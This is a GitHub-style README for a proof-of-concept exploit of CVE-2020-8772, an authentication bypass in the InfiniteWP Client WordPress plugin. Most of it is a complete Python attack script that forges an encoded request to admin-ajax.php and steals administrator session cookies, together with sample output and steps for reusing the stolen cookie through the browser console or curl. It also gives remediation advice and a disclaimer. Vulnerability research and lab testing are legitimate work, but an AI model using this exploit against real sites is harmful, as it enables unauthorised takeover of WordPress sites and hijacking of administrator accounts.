# Script-for-authentication-bypass-through-infinitewp-plugin-for-wordpress

# CVE-2020-8772 – InfiniteWP Client Authentication Bypass

[![License](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)
[![Python 3.6+](https://img.shields.io/badge/python-3.6+-blue.svg)](https://www.python.org/downloads/)

## 📖 Description

This repository contains a **proof‑of‑concept (PoC) exploit** for **CVE‑2020‑8772**, an authentication bypass vulnerability in the **InfiniteWP Client** plugin for WordPress (versions **< 1.9.4.5**).

An unauthenticated attacker can send a specially crafted request to `wp-admin/admin-ajax.php` and obtain a valid `wordpress_logged_in` session cookie for any administrator account, **without knowing the password**. This leads to a full site takeover.

> **CVE ID** : CVE‑2020‑8772  
> **CVSS Score** : 9.8 (Critical)  
> **Affected versions** : InfiniteWP Client < 1.9.4.5  
> **Patched version** : 1.9.4.5 (released 2020‑01‑08)

---

## ⚙️ How It Works

The plugin fails to properly verify the origin of a request to its internal API. By sending a JSON payload wrapped in the string `_IWP_JSON_PREFIX_`, the attacker can impersonate the InfiniteWP Admin Panel and request a new session for an existing user. The plugin returns full authentication cookies for that user.

---

## 🧪 Lab Setup (Test Environment)

To test this vulnerability safely, you need a WordPress site with the vulnerable plugin installed.

### 1. Install WordPress (Windows/Linux VM)

We assume your WordPress is accessible at:  
`http://192.168.56.104/wordpress` (adjust IP/path as needed).

### 2. Install the Vulnerable Plugin

Download **InfiniteWP Client version 1.9.4.4** (or any version < 1.9.4.5):  
👉 [iwp-client.1.9.4.4.zip](https://downloads.wordpress.org/plugin/iwp-client.1.9.4.4.zip)

Then:

- Upload and activate the plugin via **WordPress Admin → Plugins → Add New → Upload Plugin**.  
- No further configuration is required – the vulnerable code is already active.

### 3. Create an Administrator Account (if needed)

Make sure you have at least one administrator account. Note the **exact username** (case‑sensitive). In this guide we use `akai` (you can use `admin` or any other).

---

## 🐍 Exploit Script (Python 3)

### Requirements

- Python 3.6+
- `requests` library

Install dependencies:

```bash
pip3 install requests
Script: iwp_auth_bypass.py
python
#!/usr/bin/env python3
import requests
import base64
import argparse
import sys
import json

def exploit(target_url, username):
    target = target_url.rstrip('/')
    endpoint = f"{target}/wp-admin/admin-ajax.php"
    payload = {"iwp_action": "add_site", "params": {"username": username}}
    b64_payload = base64.b64encode(json.dumps(payload).encode()).decode()
    data = f"_IWP_JSON_PREFIX_{b64_payload}"
    
    print(f"[*] Target  : {target}")
    print(f"[*] Endpoint: {endpoint}")
    print(f"[*] Username: {username}")
    
    try:
        r = requests.post(endpoint, data=data, allow_redirects=False, timeout=10)
    except Exception as e:
        print(f"[-] Request failed: {e}")
        return False
    
    for cookie in r.cookies:
        if cookie.name.startswith('wordpress_logged_in'):
            print("\n[+] Exploit successful!")
            print(f"    Cookie name : {cookie.name}")
            print(f"    Cookie value: {cookie.value[:80]}...")
            print(f"    Path        : {cookie.path}")
            print("\n[+] Use this JavaScript in your browser console (on the target site):")
            print(f'document.cookie = "{cookie.name}={cookie.value}; path={cookie.path}";')
            print(f'window.location.href = "{target}/wp-admin/";')
            return True
    print("[-] No 'wordpress_logged_in' cookie returned.")
    return False

def main():
    parser = argparse.ArgumentParser(description="CVE-2020-8772 InfiniteWP Client Auth Bypass")
    parser.add_argument("-u", "--url", required=True, help="WordPress base URL (e.g., http://192.168.56.104/wordpress)")
    parser.add_argument("-U", "--username", required=True, help="Administrator username")
    args = parser.parse_args()
    success = exploit(args.url, args.username)
    sys.exit(0 if success else 1)

if __name__ == "__main__":
    main()
🚀 Usage
Run the script from your attacker machine (e.g., Kali Linux):

bash
python3 iwp_auth_bypass.py -u http://192.168.56.104/wordpress -U akai
Expected output (success):

text
[*] Target  : http://192.168.56.104/wordpress
[*] Endpoint: http://192.168.56.104/wordpress/wp-admin/admin-ajax.php
[*] Username: akai

[+] Exploit successful!
    Cookie name : wordpress_logged_in_bbfa5b726c6b7a9cf3cda9370be3ee91
    Cookie value: AkAi|1777717573|...
    Path        : /wordpress/

[+] Use this JavaScript in your browser console (on the target site):
document.cookie = "wordpress_logged_in_bbfa5b726c6b7a9cf3cda9370be3ee91=AkAi|1777717573|...; path=/wordpress/";
window.location.href = "http://192.168.56.104/wordpress/wp-admin/";
Using the Stolen Cookie
Browser method : Open http://192.168.56.104/wordpress/, press F12 to open Developer Tools → Console, paste the document.cookie line, then refresh. You will be logged in as the administrator.

curl method :

bash
curl -b "wordpress_logged_in_xxx=yyy" http://192.168.56.104/wordpress/wp-admin/
🛡️ Remediation
Update the InfiniteWP Client plugin to version 1.9.4.5 or later immediately.

If the plugin is not needed, deactivate and remove it.

Reset the passwords of all administrator accounts after updating.

Monitor server logs for any suspicious POST requests to wp-admin/admin-ajax.php containing _IWP_JSON_PREFIX_.

📚 References
NVD Entry – CVE-2020-8772

Original Write‑up – 0day.work

Sucuri Analysis

Plugin Page on WordPress.org

⚠️ Legal Disclaimer
This tool is provided for educational purposes and authorised security testing only.
Unauthorised use against systems you do not own or have explicit written permission to test may violate local, state, and federal laws.
The author assumes no liability for misuse or damage caused by this software.

📄 License
This project is licensed under the MIT License – see the LICENSE file for details.

text

---

## ✅ Next Steps

1. **Save this content** as `README.md` in your repository folder.
2. **Add the Python script** as `iwp_auth_bypass.py` (or any name you prefer).
3. **Commit and push** to GitHub:

```bash
git add README.md iwp_auth_bypass.py
git commit -m "Add working exploit for CVE-2020-8772"
git push
